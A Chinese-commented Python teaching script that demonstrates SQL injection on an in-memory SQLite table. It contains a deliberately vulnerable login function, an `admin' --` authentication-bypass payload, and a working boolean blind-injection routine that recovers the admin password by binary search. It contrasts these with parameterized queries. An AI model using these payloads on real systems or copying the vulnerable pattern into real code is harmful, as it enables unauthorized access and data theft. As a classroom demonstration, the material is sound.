# -*- coding: utf-8 -*-
"""
课 4 实战 · SQL 注入本地演示（SQLite，绝对安全）

演示 4 件事：
  1. 正常登录（密码对 / 错）
  2. 注入 `' --` 绕过密码
  3. 参数化查询免疫注入
  4. 布尔盲注 + 二分法，把密码"猜"出来

运行：python sql_injection_demo.py
"""
import sqlite3

# ---------- 1. 建假数据库（内存里，跑完就消失，不落盘） ----------
conn = sqlite3.connect(":memory:")
cur = conn.cursor()
cur.execute("CREATE TABLE users (id INTEGER PRIMARY KEY, name TEXT, password TEXT, phone TEXT)")
cur.executemany("INSERT INTO users (name, password, phone) VALUES (?,?,?)", [
    ("admin",    "abc123",   "13800138000"),
    ("zhangsan", "p@ssw0rd", "13900139000"),
    ("lisi",     "qwerty",   "13700137000"),
])


# ---------- 2. 两个登录函数：一个有漏洞，一个安全 ----------
def vulnerable_login(name, pwd):
    """有漏洞：直接把用户输入拼进 SQL 字符串"""
    sql = f"SELECT * FROM users WHERE name='{name}' AND password='{pwd}'"
    cur.execute(sql)
    return cur.fetchall()


def safe_login(name, pwd):
    """安全：参数化查询（用 ? 占位，输入当纯数据）"""
    sql = "SELECT * FROM users WHERE name=? AND password=?"
    cur.execute(sql, (name, pwd))
    return cur.fetchall()


def show(title):
    print("\n" + "=" * 58)
    print(" " + title)
    print("=" * 58)


# ---------- 演示 1：正常登录 ----------
show("演示 1 · 正常登录")
print("  密码错误 →", "登录成功" if vulnerable_login("admin", "wrong") else "登录失败")
print("  密码正确 →", "登录成功" if vulnerable_login("admin", "abc123") else "登录失败")

# ---------- 演示 2：注入绕过 ----------
show("演示 2 · 注入 `' --` 绕过密码")
print("  用户名输入: admin' --")
print("  密码随便填: xxxxxx")
rows = vulnerable_login("admin' --", "xxxxxx")
print("  结果 →", "登录成功（密码被绕过了！）" if rows else "登录失败")
print("  实际执行的 SQL：")
print("    SELECT * FROM users WHERE name='admin' --' AND password='xxxxxx'")
print("                                   ↑ 从这里开始全部被注释掉")

# ---------- 演示 3：参数化免疫 ----------
show("演示 3 · 参数化查询免疫注入")
rows = safe_login("admin' --", "xxxxxx")
print("  同样输入 admin' -- →", "登录成功" if rows else "登录失败（被挡住了）")
print("  因为 ? 占位符把输入当纯数据，' 和 -- 都失效")

# ---------- 演示 4：布尔盲注 + 二分法 ----------
show("演示 4 · 布尔盲注：把 admin 的密码'猜'出来")

query_count = [0]


def blind_ge(pos, code):
    """注入条件：password 第 pos 位的 unicode 码 >= code ?"""
    query_count[0] += 1
    payload = f"admin' AND unicode(substr(password,{pos},1))>={code} --"
    cur.execute(f"SELECT * FROM users WHERE name='{payload}'")
    return len(cur.fetchall()) > 0   # 有返回行 = 条件成立


def blind_len_is(n):
    """注入条件：password 长度 = n ?"""
    query_count[0] += 1
    payload = f"admin' AND length(password)={n} --"
    cur.execute(f"SELECT * FROM users WHERE name='{payload}'")
    return len(cur.fetchall()) > 0

# ① 先猜长度
pwd_len = None
for n in range(1, 21):
    if blind_len_is(n):
        pwd_len = n
        break
print(f"  ① 先盲注猜长度：{pwd_len}")

# ② 用二分法逐位猜
print("  ② 再用二分法逐位猜：")
password = ""
for pos in range(1, pwd_len + 1):
    low, high = 48, 122   # ascii 范围：'0'=48 ... 'z'=122
    while low < high:
        mid = (low + high + 1) // 2
        if blind_ge(pos, mid):
            low = mid
        else:
            high = mid - 1
    ch = chr(low)
    password += ch
    print(f"     第 {pos} 位 = '{ch}'   (ascii {low})")

# ③ 结果
print(f"  ③ 破解结果：admin 的密码 = '{password}'")
print(f"  ④ 全程只发了 {query_count[0]} 次请求")
print(f"     （顺序试平均要 31×{pwd_len}={31 * pwd_len} 次，二分法快得多）")

show("完")
print("  这就是功能 8（布尔盲注）+ 功能 9（脱库）的核心原理。")
print("  本演示只用内存数据库，不碰任何真实网站。")
